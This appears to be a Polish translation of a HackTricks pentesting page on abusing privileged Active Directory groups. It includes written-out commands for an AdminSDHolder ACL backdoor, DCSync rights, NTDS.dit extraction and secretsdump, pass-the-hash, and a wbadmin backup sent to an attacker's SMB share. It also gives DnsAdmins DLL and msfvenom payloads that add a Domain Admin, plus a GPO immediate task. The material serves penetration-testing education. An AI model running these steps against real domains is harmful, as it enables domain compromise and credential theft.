# <span class="translation-source-anchor" id="privileged-groups"></span>Grupy uprzywilejowane

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="well-known-groups-with-administration-privileges"></span>Powszechnie znane grupy z uprawnieniami administracyjnymi

- **Administrators**
- **Domain Admins**
- **Enterprise Admins**

## Account Operators

Ta grupa może tworzyć konta i grupy, które nie mają uprawnień administracyjnych w domenie. Ponadto umożliwia logowanie lokalne do kontrolera domeny (DC).

Aby zidentyfikować członków tej grupy, wykonuje się następujące polecenie:

```bash
Get-NetGroupMember -Identity "Account Operators" -Recurse
```

Dodawanie nowych użytkowników jest dozwolone, podobnie jak logowanie lokalne do kontrolera domeny (DC).<sup>[[1]](#references)</sup>

Warunkowa ścieżka od zarządzania kontami do uzyskania lokalnych uprawnień administratora prowadzi przez **zwykłą grupę z delegowanym uprawnieniem do odczytu hasła LAPS komputera**. Sprawdź efektywne uprawnienia do modyfikowania członkostwa w tej konkretnej grupie, czy jest ona chroniona oraz czy nowe lub kontrolowane konto rzeczywiście może do niej dołączyć. Odśwież token konta przed sprawdzeniem uprawnienia do odczytu hasła LAPS komputera docelowego. W przypadku szyfrowanego Windows LAPS uprawnienie do odczytu danych z katalogu i uprawnienie do odszyfrowania hasła to odrębne wymagania; samo członkostwo w grupie lub w Account Operators nie potwierdza spełnienia żadnego z nich. Zobacz [zakres uprawnień Account Operators według Microsoftu](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-groups) oraz [delegowanie uprawnień Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-scenarios-windows-server-active-directory).

## <span class="translation-source-anchor" id="adminsdholder-group"></span>Grupa AdminSDHolder

Lista kontroli dostępu (ACL) grupy **AdminSDHolder** ma kluczowe znaczenie, ponieważ określa uprawnienia dla wszystkich „chronionych grup” w Active Directory, w tym grup o wysokich uprawnieniach. Mechanizm ten zapewnia bezpieczeństwo tych grup, zapobiegając nieautoryzowanym zmianom.

Atakujący mógłby to wykorzystać, modyfikując ACL grupy **AdminSDHolder** i przyznając zwykłemu użytkownikowi pełne uprawnienia. W praktyce dałoby to temu użytkownikowi pełną kontrolę nad wszystkimi chronionymi grupami. Gdyby uprawnienia tego użytkownika zostały zmienione lub usunięte, w ciągu godziny zostałyby automatycznie przywrócone ze względu na sposób działania systemu.<sup>[[14]](#references)</sup>

Aktualna dokumentacja Windows Server nadal traktuje kilka wbudowanych grup operatorskich jako obiekty **chronione** (`Account Operators`, `Backup Operators`, `Print Operators`, `Server Operators`, `Domain Admins`, `Enterprise Admins`, `Key Admins`, `Enterprise Key Admins` itd.). Proces **SDProp** działa domyślnie co 60 minut na **PDC Emulator**, ustawia `adminCount=1` i wyłącza dziedziczenie uprawnień dla chronionych obiektów. Ma to znaczenie zarówno dla utrzymywania dostępu, jak i dla wyszukiwania użytkowników, którzy zostali usunięci z chronionej grupy, ale nadal mają ACL z wyłączonym dziedziczeniem.<sup>[[12]](#references)</sup>

Polecenia służące do przeglądania członków i modyfikowania uprawnień obejmują:

```bash
Get-NetGroupMember -Identity "AdminSDHolder" -Recurse
Add-DomainObjectAcl -TargetIdentity 'CN=AdminSDHolder,CN=System,DC=testlab,DC=local' -PrincipalIdentity matt -Rights All
Get-ObjectAcl -SamAccountName "Domain Admins" -ResolveGUIDs | ?{$_.IdentityReference -match 'spotless'}
```

```powershell
# Hunt users/groups that still have adminCount=1
Get-ADObject -LDAPFilter '(adminCount=1)' -Properties adminCount,distinguishedName |
  Select-Object distinguishedName
```

Dostępny jest skrypt przyspieszający proces przywracania: [Invoke-ADSDPropagation.ps1](https://github.com/edemilliere/ADSI/blob/master/Invoke-ADSDPropagation.ps1).

Więcej informacji można znaleźć na stronie [ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence).<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="ad-recycle-bin"></span>Kosz usługi AD

Widoczność usuniętych obiektów zależy od efektywnych uprawnień w katalogu; sama nazwa grupy nie dowodzi, że bieżąca tożsamość może wyświetlić lub przywrócić obiekt. Kosz usługi AD musiał być włączony przed usunięciem obiektu, aby możliwe było jego pełne przywrócenie. Przywrócenie wymaga również uprawnienia Reanimate-Tombstones do katalogu głównego kontekstu nazewnictwa, uprawnień do zmiany nazwy oraz uprawnienia CREATE_CHILD do kontenera docelowego. [Wskazówki firmy Microsoft dotyczące Kosza usługi AD](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/adac/active-directory-recycle-bin) oraz [reguły autoryzacji przywracania usuniętych obiektów](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c7279698-8aed-4e0b-b750-97c29f11b004) rozróżniają te warunki. Uprawniona tożsamość mająca dostęp do odczytu usuniętych obiektów może przeglądać rekordy, które mogą ujawnić poufne informacje:

```bash
Get-ADObject -filter 'isDeleted -eq $true' -includeDeletedObjects -Properties *
```

Jest to przydatne do **odtwarzania wcześniejszych ścieżek uzyskania uprawnień**. Usunięte obiekty mogą nadal ujawniać `lastKnownParent`, `memberOf`, `sIDHistory`, `adminCount`, stare SPN-y lub DN usuniętej grupy uprzywilejowanej, którą inny operator może później przywrócić.

Atrybuty zdefiniowane przez aplikację mogą również zachowywać stare dane uwierzytelniające, dopóki obiekt pozostaje w stanie usuniętym. Należy potraktować to jako osobny trop do sprawdzenia: bieżąca tożsamość musi mieć uprawnienia do wyliczenia usuniętego obiektu **oraz** odczytu tego atrybutu, jego wartość musi stanowić użyteczne dane uwierzytelniające, a nadal aktywny podmiot musi je akceptować. Samo członkostwo w grupie lub nazwa usuniętego konta nie dowodzą spełnienia żadnego z tych warunków; podczas rutynowego wyliczania należy unikać wyświetlania wartości danych uwierzytelniających. [Dokumentacja firmy Microsoft dotycząca Kosza usługi Active Directory](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/adac/active-directory-recycle-bin) opisuje zachowywanie atrybutów po usunięciu obiektu.

```powershell
Get-ADObject -Filter 'isDeleted -eq $true' -IncludeDeletedObjects `
  -Properties samAccountName,lastKnownParent,memberOf,sIDHistory,adminCount,servicePrincipalName |
  Select-Object samAccountName,lastKnownParent,adminCount,sIDHistory,servicePrincipalName
```

### <span class="translation-source-anchor" id="reanimating-a-deleted-account-through-delegated-acls"></span>Przywracanie usuniętego konta przez delegowane listy ACL

Wynik `WRITE` zwrócony przez narzędzie analizujące ACL dla usuniętego konta jest wskazówką, a nie dowodem, że wszystkie uprawnienia potrzebne do przywrócenia konta są skuteczne.<sup>[[18]](#references)</sup> Sprawdź bezpośrednio listę ACL usuniętego obiektu oraz `lastKnownParent`; ścieżki w BloodHound mogą pomijać listy ACL usuniętych obiektów.<sup>[[19]](#references)</sup> Przywrócone konto może zachować hash hasła, ale jego przywrócenie nie ujawnia hasła ani nie nadaje uprawnień do jego zresetowania. Uwierzytelnienie nadal wymaga prawidłowych danych uwierzytelniających.<sup>[[19]](#references)</sup>

Aby wyliczyć ukryte usunięte konta i potwierdzić z systemu Linux uprawnienie do ich przywracania, użyj `bloodyAD` z kontrolami LDAP dotyczącymi obiektów poddanych recyklingowi i nieaktywnych powiązań. Następnie przywróć wybrane konto, wskazując jego `sAMAccountName`. Zastąp przykładową domenę, host i tożsamość wartościami właściwymi dla badanego środowiska; przed wykonaniem zapisu zweryfikuj DN obiektu docelowego oraz `lastKnownParent`.<sup>[[19]](#references)</sup>

```bash
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get writable
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get object 'DC=example,DC=local' --attr nTSecurityDescriptor --resolve-sd | grep -i Reanimate-Tombstones
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get search -c 1.2.840.113556.1.4.2064 -c 1.2.840.113556.1.4.2065 --base 'CN=Deleted Objects,DC=example,DC=local' --filter '(sAMAccountName=*)' --attr sAMAccountName,lastKnownParent,objectSid
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' set restore target.user
```

### <span class="translation-source-anchor" id="domain-controller-access"></span>Dostęp do kontrolera domeny

Dostęp do plików na kontrolerze domeny jest ograniczony, chyba że użytkownik należy do grupy `Server Operators`, co zmienia zakres jego uprawnień.

### <span class="translation-source-anchor" id="privilege-escalation"></span>Eskalacja uprawnień

Za pomocą `PsService` lub `sc` z pakietu Sysinternals można sprawdzać i modyfikować uprawnienia do usług. Grupa `Server Operators` ma na przykład pełną kontrolę nad niektórymi usługami, co umożliwia wykonywanie dowolnych poleceń i eskalację uprawnień:<sup>[[1]](#references)</sup>

```cmd
C:\> .\PsService.exe security AppReadiness
```

To polecenie pokazuje, że członkowie grupy `Server Operators` mają pełny dostęp, co umożliwia manipulowanie usługami w celu uzyskania podwyższonych uprawnień.

## <span class="translation-source-anchor" id="backup-operators"></span>Operatorzy kopii zapasowych

Członkostwo w grupie `Backup Operators` może zapewniać uprawnienia `SeBackupPrivilege` i `SeRestorePrivilege` na hoście, zależnie od jego lokalnych zasad i sesji logowania. Sprawdź **efektywny token procesu wykonującego polecenia** za pomocą `whoami /groups` i `whoami /priv`: samo członkostwo nie dowodzi, że uprawnienie `SeBackupPrivilege` jest obecne i włączone. Jeśli uprawnienie jest obecne, ale wyłączone, można je włączyć w tym tokenie; jeśli jest nieobecne lub zostało usunięte, operacje tworzenia kopii zapasowych nie mogą z niego korzystać. `SeBackupPrivilege` umożliwia chronione operacje **odczytu** za pośrednictwem interfejsów API obsługujących kopie zapasowe (na przykład `FILE_FLAG_BACKUP_SEMANTICS` lub `robocopy /B`); `SeRestorePrivilege` to odrębne uprawnienie do operacji przywracania i zapisu. Zwykłe wyświetlanie zawartości katalogów i kopiowanie niekoniecznie korzysta z mechanizmów obsługi kopii zapasowych.<sup>[[1]](#references)</sup>

Aby wyświetlić członków grupy, wykonaj:

```bash
Get-NetGroupMember -Identity "Backup Operators" -Recurse
```

### <span class="translation-source-anchor" id="local-attack"></span>Atak lokalny

Na hoście, na którym efektywny token ma `SeBackupPrivilege`, poniższe kopiowanie z użyciem uprawnień do tworzenia kopii zapasowych może odczytać chroniony plik:

1. Zaimportuj niezbędne biblioteki:

```bash
Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll
```

2. Jeśli uprawnienie jest dostępne, ale wyłączone, włącz je i zweryfikuj jego stan w tym procesie:

```bash
Set-SeBackupPrivilege
Get-SeBackupPrivilege
```

3. Skopiuj plik z katalogu o ograniczonym dostępie, na przykład:

```bash
dir C:\Users\Administrator\
Copy-FileSeBackupPrivilege C:\Users\Administrator\report.pdf c:\temp\x.pdf -Overwrite
```

### <span class="translation-source-anchor" id="ad-attack"></span>Atak na AD

`NTDS.dit` to baza danych Active Directory na **kontrolerze domeny (DC)**. Ta metoda wymaga odpowiedniego tokenu na kontrolerze domeny oraz dostępu do woluminu zawierającego bazę danych; członkostwo w grupie Backup Operators w innym miejscu nie zapewnia dostępu do konkretnego kontrolera domeny. Używana baza danych jest zwykle zablokowana, dlatego przed jej skopiowaniem należy skorzystać z dostępnej kopii w tle lub innej funkcji tworzenia kopii zapasowych. Utworzenie lub udostępnienie kopii w tle zależy również od konfiguracji VSS na danym hoście oraz uprawnień osoby wykonującej operację. Poniższy przykład zakłada, że kontroler domeny przechowuje `NTDS.dit` na dysku `C:` w katalogu `\Windows\NTDS`; jeśli jest inaczej, dostosuj wolumin i ścieżkę.

#### <span class="translation-source-anchor" id="using-diskshadowexe"></span>Użycie diskshadow.exe

1. Jeśli masz odpowiednie uprawnienia, utwórz kopię w tle dysku `C:` kontrolera domeny i udostępnij ją jako `F:`:

```cmd
diskshadow.exe
set verbose on
set metadata C:\Windows\Temp\meta.cab
set context clientaccessible
begin backup
add volume C: alias cdrive
create
expose %cdrive% F:
end backup
exit
```

2. Skopiuj `NTDS.dit` z kopii w tle:

```cmd
mkdir C:\Tools
Copy-FileSeBackupPrivilege F:\Windows\NTDS\ntds.dit C:\Tools\ntds.dit
```

Alternatywnie użyj `robocopy` do kopiowania plików:

```cmd
robocopy /B F:\Windows\NTDS C:\Tools ntds.dit
```

3. Zapisz gałąź rejestru `SYSTEM` kontrolera domeny na potrzeby ekstrakcji offline. `SAM` to lokalna baza danych kont na systemach członkowskich; gałąź rejestru `SAM` kontrolera domeny nie zastępuje `NTDS.dit` ani nie jest źródłem hasha hasła domenowego konta Administrator:

```cmd
reg save HKLM\SYSTEM C:\Tools\SYSTEM.SAV
```

4. Przenieś pliki `ntds.dit` i `SYSTEM.SAV` na hosta analitycznego i wyodrębnij hashe kont domenowych. Zapisana kopia rejestru `SAM` z komputera należącego do domeny wraz z odpowiadającą jej kopią rejestru `SYSTEM` pozwala zamiast tego uzyskać hashe kont lokalnych:

```shell-session
secretsdump.py -ntds ntds.dit -system SYSTEM.SAV LOCAL
```

5. Jeśli z pliku `NTDS.dit` odzyskano hash administratora **domeny**, można sprawdzić, czy pozwala on na uwierzytelnienie w domenie. Hash lokalnego administratora z pliku `SAM.SAV` jest innym poświadczeniem i nie pozwala uwierzytelnić się jako administrator domeny.<sup>[[11]](#references)</sup>

```bash
# Use the recovered domain Administrator NT hash to authenticate without the cleartext password
netexec winrm <DC_FQDN> -d <DOMAIN> -u Administrator -H <ADMIN_NT_HASH> -x "whoami"

# Or execute via SMB using an exec method
netexec smb <DC_FQDN> -d <DOMAIN> -u Administrator -H <ADMIN_NT_HASH> --exec-method smbexec -x cmd
```

#### <span class="translation-source-anchor" id="using-wbadminexe"></span>Użycie wbadmin.exe

1. Przygotuj system plików NTFS dla serwera SMB na maszynie atakującego i zapisz poświadczenia SMB w pamięci podręcznej na maszynie docelowej.
2. Użyj `wbadmin.exe` do utworzenia kopii zapasowej systemu i wyodrębnienia pliku `NTDS.dit`:
   ```cmd
   net use X: \\<AttackIP>\sharename /user:smbuser password
   echo "Y" | wbadmin start backup -backuptarget:\\<AttackIP>\sharename -include:c:\windows\ntds
   wbadmin get versions
   echo "Y" | wbadmin start recovery -version:<date-time> -itemtype:file -items:c:\windows\ntds\ntds.dit -recoverytarget:C:\ -notrestoreacl
   ```

Praktyczną demonstrację można obejrzeć w [FILMIE DEMONSTRACYJNYM Z IPPSEC](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610s).

## DnsAdmins

Członkowie grupy **DnsAdmins** mogą wykorzystać swoje uprawnienia do załadowania dowolnej biblioteki DLL z uprawnieniami SYSTEM na serwerze DNS, który często działa na kontrolerze domeny. Daje to znaczne możliwości wykorzystania tych uprawnień.

Aby wyświetlić członków grupy DnsAdmins, użyj:

```bash
Get-NetGroupMember -Identity "DnsAdmins" -Recurse
```

### <span class="translation-source-anchor" id="execute-arbitrary-dll-cve202140469"></span>Wykonanie dowolnej biblioteki DLL (CVE‑2021‑40469)

> [!NOTE]
> Ta luka umożliwia wykonanie dowolnego kodu z uprawnieniami SYSTEM w usłudze DNS (zwykle na kontrolerach domeny). Problem ten naprawiono w 2021 roku.

Członkowie grupy mogą sprawić, że serwer DNS załaduje dowolną bibliotekę DLL (lokalnie albo z udziału zdalnego), używając poleceń takich jak:

```bash
dnscmd [dc.computername] /config /serverlevelplugindll c:\path\to\DNSAdmin-DLL.dll
dnscmd [dc.computername] /config /serverlevelplugindll \\1.2.3.4\share\DNSAdmin-DLL.dll
An attacker could modify the DLL to add a user to the Domain Admins group or execute other commands with SYSTEM privileges. Example DLL modification and msfvenom usage:

# If dnscmd is not installed run from aprivileged PowerShell session:
Install-WindowsFeature -Name RSAT-DNS-Server -IncludeManagementTools
```

```c
// Modify DLL to add user
DWORD WINAPI DnsPluginInitialize(PVOID pDnsAllocateFunction, PVOID pDnsFreeFunction)
{
    system("C:\\Windows\\System32\\net.exe user Hacker T0T4llyrAndOm... /add /domain");
    system("C:\\Windows\\System32\\net.exe group \"Domain Admins\" Hacker /add /domain");
}
```

```bash
// Generate DLL with msfvenom
msfvenom -p windows/x64/exec cmd='net group "domain admins" <username> /add /domain' -f dll -o adduser.dll
```

Ponowne uruchomienie usługi DNS (co może wymagać dodatkowych uprawnień) jest konieczne, aby biblioteka DLL została załadowana:

```csharp
sc.exe \\dc01 stop dns
sc.exe \\dc01 start dns
```

Więcej szczegółów na temat tego wektora ataku można znaleźć na ired.team.

#### Mimilib.dll

Do wykonywania poleceń można również użyć mimilib.dll, modyfikując ją tak, aby uruchamiała określone polecenia lub powłoki zwrotne. [Więcej informacji znajduje się w tym wpisie](https://www.labofapenetrationtester.com/2017/05/abusing-dnsadmins-privilege-for-escalation-in-active-directory.html).<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="wpad-record-for-mitm"></span>Rekord WPAD do ataku MitM

Członkowie DnsAdmins mogą manipulować rekordami DNS, aby przeprowadzać ataki typu Man-in-the-Middle (MitM): po wyłączeniu globalnej listy blokowanych zapytań mogą utworzyć rekord WPAD. Do podszywania się i przechwytywania ruchu sieciowego można użyć narzędzi takich jak Responder lub Inveigh.

### Event Log Readers
Członkowie tej grupy mają dostęp do dzienników zdarzeń, w których mogą znaleźć poufne informacje, takie jak hasła w postaci jawnej lub szczegóły wykonanych poleceń:

```bash
# Get members and search logs for sensitive information
Get-NetGroupMember -Identity "Event Log Readers" -Recurse
Get-WinEvent -LogName security | where { $_.ID -eq 4688 -and $_.Properties[8].Value -like '*/user*'}
```

## <span class="translation-source-anchor" id="exchange-windows-permissions"></span>Uprawnienia Exchange w systemie Windows

Ta grupa może modyfikować listy DACL obiektu domeny, co potencjalnie pozwala nadać uprawnienia DCSync. Techniki eskalacji uprawnień wykorzystujące tę grupę opisano szczegółowo w repozytorium Exchange-AD-Privesc w serwisie GitHub.

```bash
# List members
Get-NetGroupMember -Identity "Exchange Windows Permissions" -Recurse
```

Jeśli możesz działać jako członek tej grupy, klasycznym sposobem jej nadużycia jest nadanie podmiotowi kontrolowanemu przez atakującego uprawnień do replikacji wymaganych do przeprowadzenia ataku [DCSync](dcsync.md):

```bash
Add-DomainObjectAcl -TargetIdentity "DC=testlab,DC=local" -PrincipalIdentity attacker -Rights DCSync
Get-ObjectAcl -DistinguishedName "DC=testlab,DC=local" -ResolveGUIDs | ?{$_.IdentityReference -match 'attacker'}
```

Historycznie **PrivExchange** łączył dostęp do skrzynki pocztowej, wymuszenie uwierzytelnienia Exchange i przekazanie uwierzytelnienia do LDAP, aby uzyskać dostęp do tego samego mechanizmu. Nawet tam, gdzie tę ścieżkę przekazywania uwierzytelnienia zabezpieczono, bezpośrednie członkostwo w `Exchange Windows Permissions` lub kontrola nad serwerem Exchange pozostają cenną drogą do uzyskania uprawnień do replikacji domeny.

## <span class="translation-source-anchor" id="hyper-v-administrators"></span>Administratorzy Hyper-V

Administratorzy Hyper-V mają pełny dostęp do Hyper-V, co można wykorzystać do przejęcia kontroli nad zwirtualizowanymi kontrolerami domeny. Obejmuje to klonowanie działających kontrolerów domeny i wyodrębnianie hashy NTLM z pliku NTDS.dit.

### <span class="translation-source-anchor" id="exploitation-example"></span>Przykład wykorzystania

W praktyce nadużycie zwykle polega na **dostępie offline do dysków i punktów kontrolnych kontrolera domeny**, a nie na dawnych technikach lokalnej eskalacji uprawnień na hoście. Mając dostęp do hosta Hyper-V, operator może utworzyć punkt kontrolny zwirtualizowanego kontrolera domeny lub go wyeksportować, zamontować VHDX i wyodrębnić `NTDS.dit`, `SYSTEM` oraz inne poufne dane bez ingerowania w LSASS wewnątrz maszyny gościa:

```bash
# Host-side enumeration
Get-VM
Get-VHD -VMId <vm-guid>

# After exporting or checkpointing the DC, mount the disk read-only
Mount-VHD -Path 'C:\HyperV\Virtual Hard Disks\DC01.vhdx' -ReadOnly
```

Stamtąd ponownie wykorzystaj procedurę dla grupy `Backup Operators`, aby skopiować `Windows\NTDS\ntds.dit` i gałęzie rejestru w trybie offline. Powiązana procedura dotycząca plików kopii zapasowych:

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

## Group Policy Creators Owners	

Ta grupa pozwala swoim członkom tworzyć zasady grupy w domenie. Jej członkowie nie mogą jednak stosować zasad grupy do użytkowników ani grup ani edytować istniejących obiektów GPO.

Istotny niuans polega na tym, że **twórca staje się właścicielem nowego obiektu GPO** i zwykle uzyskuje wystarczające uprawnienia, by później go edytować. Oznacza to, że ta grupa jest interesująca, gdy możesz:

- utworzyć złośliwy obiekt GPO i przekonać administratora, by połączył go z docelową jednostką organizacyjną lub domeną
- edytować utworzony przez siebie obiekt GPO, który jest już połączony z przydatną lokalizacją
- wykorzystać inne delegowane uprawnienie pozwalające łączyć obiekty GPO, podczas gdy członkostwo w tej grupie daje ci możliwość ich edytowania

W praktyce wykorzystanie tych uprawnień zwykle oznacza dodanie zmiany obejmującej **zadanie natychmiastowe**, **skrypt uruchamiania**, **członkostwo w lokalnej grupie administratorów** lub **przypisanie uprawnień użytkownika** za pośrednictwem plików zasad przechowywanych w SYSVOL.<sup>[[3]](#references)[[4]](#references)[[13]](#references)[[16]](#references)</sup>

```bash
# Example with SharpGPOAbuse: add an immediate task that executes as SYSTEM
SharpGPOAbuse.exe --AddImmediateTask --TaskName "HT-Task" --Author TESTLAB\\Administrator --Command "cmd.exe" --Arguments "/c whoami > C:\\Windows\\Temp\\gpo.txt" --GPOName "Security Update"
```

Jeśli edytujesz GPO ręcznie przez `SYSVOL`, pamiętaj, że sama zmiana nie wystarczy: trzeba również zaktualizować `versionNumber`, `GPT.ini`, a czasem także `gPCMachineExtensionNames`, w przeciwnym razie klienci zignorują odświeżenie zasad.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="organization-management"></span>Zarządzanie organizacją

W środowiskach, w których wdrożono **Microsoft Exchange**, specjalna grupa o nazwie **Organization Management** ma znaczące uprawnienia. Ta grupa może **uzyskiwać dostęp do skrzynek pocztowych wszystkich użytkowników domeny** i ma **pełną kontrolę nad jednostką organizacyjną (OU) 'Microsoft Exchange Security Groups'**. Kontrola ta obejmuje grupę **`Exchange Windows Permissions`**, którą można wykorzystać do eskalacji uprawnień.

### <span class="translation-source-anchor" id="privilege-exploitation-and-commands"></span>Wykorzystanie uprawnień i polecenia

#### Print Operators

Członkowie grupy **Print Operators** mają kilka uprawnień, w tym **`SeLoadDriverPrivilege`**, które umożliwia im **lokalne logowanie się do kontrolera domeny**, wyłączanie go i zarządzanie drukarkami. Aby wykorzystać te uprawnienia, zwłaszcza jeśli **`SeLoadDriverPrivilege`** nie jest widoczne w kontekście bez podwyższonych uprawnień, konieczne jest obejście kontroli konta użytkownika (UAC).<sup>[[1]](#references)</sup>

Aby wyświetlić listę członków tej grupy, używa się następującego polecenia PowerShell:

```bash
Get-NetGroupMember -Identity "Print Operators" -Recurse
```

Na kontrolerach domeny ta grupa jest niebezpieczna, ponieważ domyślna zasada kontrolerów domeny przyznaje uprawnienie **`SeLoadDriverPrivilege`** grupie `Print Operators`. Jeśli uzyskasz token z podwyższonymi uprawnieniami należący do członka tej grupy, możesz włączyć to uprawnienie i załadować podpisany, lecz podatny sterownik, aby uzyskać uprawnienia jądra lub konta SYSTEM.<sup>[[2]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[10]](#references)[[17]](#references)</sup> Szczegóły dotyczące obsługi tokenów znajdziesz w sekcji [Tokeny dostępu](../windows-local-privilege-escalation/access-tokens.md).

#### <span class="translation-source-anchor" id="remote-desktop-users"></span>Użytkownicy pulpitu zdalnego

Członkowie tej grupy mają dostęp do komputerów przez protokół pulpitu zdalnego (RDP). Aby wyświetlić listę jej członków, można użyć poleceń PowerShell:

```bash
Get-NetGroupMember -Identity "Remote Desktop Users" -Recurse
Get-NetLocalGroupMember -ComputerName <pc name> -GroupName "Remote Desktop Users"
```

Więcej informacji na temat wykorzystania RDP można znaleźć w materiałach poświęconych testom penetracyjnym.

#### <span class="translation-source-anchor" id="remote-management-users"></span>Użytkownicy zdalnego zarządzania

Członkowie tej grupy mogą uzyskiwać dostęp do komputerów przez **Windows Remote Management (WinRM)**. Członków tej grupy można wyliczyć za pomocą:

```bash
Get-NetGroupMember -Identity "Remote Management Users" -Recurse
Get-NetLocalGroupMember -ComputerName <pc name> -GroupName "Remote Management Users"
```

W przypadku technik wykorzystania związanych z **WinRM** należy zapoznać się z odpowiednią dokumentacją.

#### <span class="translation-source-anchor" id="server-operators"></span>Operatorzy serwerów

Ta grupa ma uprawnienia do wykonywania różnych operacji konfiguracyjnych na kontrolerach domeny, w tym do tworzenia i przywracania kopii zapasowych, zmiany czasu systemowego oraz wyłączania systemu.<sup>[[1]](#references)</sup> Aby wyświetlić jej członków, należy użyć następującego polecenia:

```bash
Get-NetGroupMember -Identity "Server Operators" -Recurse
```

Na kontrolerach domeny członkowie grupy `Server Operators` zwykle mają wystarczające uprawnienia, by **zmieniać konfigurację usług lub je uruchamiać i zatrzymywać**, a ponadto otrzymują `SeBackupPrivilege`/`SeRestorePrivilege` na mocy domyślnej polityki kontrolerów domeny. W praktyce sprawia to, że grupa ta stanowi pomost między **nadużywaniem uprawnień do sterowania usługami** a **wyodrębnianiem NTDS**:

```cmd
sc.exe \\dc01 query
sc.exe \\dc01 qc <service>
.\PsService.exe security <service>
```

Brak możliwości wyświetlenia listy usług nie wyklucza dostępu do **znanej usługi**. Service Control Manager sprawdza uprawnienie `SC_MANAGER_ENUMERATE_SERVICE` potrzebne do wyświetlenia listy oddzielnie od `SC_MANAGER_CONNECT`; otwarcie usługi o określonej nazwie wymaga sprawdzenia jej własnych uprawnień, w tym `SERVICE_CHANGE_CONFIG` i `SERVICE_START`. Sprawdź obowiązujący token i listę ACL tej usługi, nawet jeśli ogólne polecenie `sc.exe query` kończy się niepowodzeniem. Same uprawnienia do zmiany konfiguracji wskazują jedynie potencjalną możliwość: tożsamość, pod którą działa usługa, uprawnienia do jej uruchamiania i zatrzymywania oraz dostępny sposób jej wyzwolenia nadal decydują o tym, czy możliwe jest przejście na wyższy poziom uprawnień. Zobacz [dokumentację firmy Microsoft dotyczącą praw dostępu do usług](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights).

Jeśli lista ACL usługi przyznaje tej grupie uprawnienia do zmiany konfiguracji i uruchamiania usługi, skonfiguruj usługę tak, aby uruchamiała dowolne polecenie, uruchom ją jako `LocalSystem`, a następnie przywróć pierwotną wartość `binPath`. Jeśli zarządzanie usługą jest zablokowane, skorzystaj z opisanych wyżej technik dotyczących grupy `Backup Operators`, aby skopiować `NTDS.dit`.

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [ired.team – Konta uprzywilejowane i uprawnienia tokenów](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [2] [Tarlogic – Wykorzystanie SeLoadDriverPrivilege do eskalacji uprawnień](https://www.tarlogic.com/en/blog/abusing-seloaddriverprivilege-for-privilege-escalation/)
- [3] [harmj0y – Wykorzystanie uprawnień GPO](https://blog.harmj0y.net/redteaming/abusing-gpo-permissions/)
- [4] [rastamouse – Wykorzystanie GPO, część 1 (Internet Archive)](https://web.archive.org/web/20190416075109/https://rastamouse.me/2019/01/gpo-abuse-part-1/)
- [5] [killswitch-GUI – HotLoad-Driver (ntloaddriver.cpp)](https://github.com/killswitch-GUI/HotLoad-Driver/blob/master/NtLoadDriver/EXE/NtLoadDriver-C%2B%2B/ntloaddriver.cpp#L13)
- [6] [tandasat – ExploitCapcom](https://github.com/tandasat/ExploitCapcom)
- [7] [TarlogicSecurity – EoPLoadDriver (eoploaddriver.cpp)](https://github.com/TarlogicSecurity/EoPLoadDriver/blob/master/eoploaddriver.cpp)
- [8] [FuzzySecurity – Capcom-Rootkit (Capcom.sys)](https://github.com/FuzzySecurity/Capcom-Rootkit/blob/master/Driver/Capcom.sys)
- [9] [SpecterOps – Przewodnik dla red teamerów po GPO i jednostkach organizacyjnych](https://posts.specterops.io/a-red-teamers-guide-to-gpos-and-ous-f0d03976a31e)
- [10] [Microsoft Learn – Funkcja ZwLoadDriver](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-zwloaddriver)
- [11] [HTB: Baby — Anonimowy LDAP → Password spraying → SeBackupPrivilege → Administrator domeny](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)
- [12] [Microsoft Learn – Dodatek C: Chronione konta i grupy w Active Directory](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/security-best-practices/appendix-c--protected-accounts-and-groups-in-active-directory)
- [13] [WithSecure Labs – SharpGPOAbuse](https://labs.withsecure.com/tools/sharpgpoabuse)
- [14] [ired.team – Jak wykorzystać AdminSDHolder i umieścić w nim backdoora, aby utrzymać uprawnienia administratora domeny](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence)
- [15] [Lab of a Penetration Tester – Wykorzystanie uprawnień DnsAdmins do eskalacji uprawnień w Active Directory](https://www.labofapenetrationtester.com/2017/05/abusing-dnsadmins-privilege-for-escalation-in-active-directory.html)
- [16] [BloodHound – Informacje o wykorzystaniu krawędzi GenericAll](https://bloodhound.specterops.io/resources/edges/generic-all)
- [17] [Undocumented NT Internals – Funkcja NtLoadDriver (Internet Archive)](https://web.archive.org/web/20200313000124/http://undocumented.ntinternals.net/index.html?page=UserMode%2FUndocumented%20Functions%2FExecutable%20Images%2FNtLoadDriver.html)
- [18] [MS-ADTS - Reguły autoryzacji przywracania usuniętych obiektów](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c7279698-8aed-4e0b-b750-97c29f11b004)
- [19] [0xdf - HTB: Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)

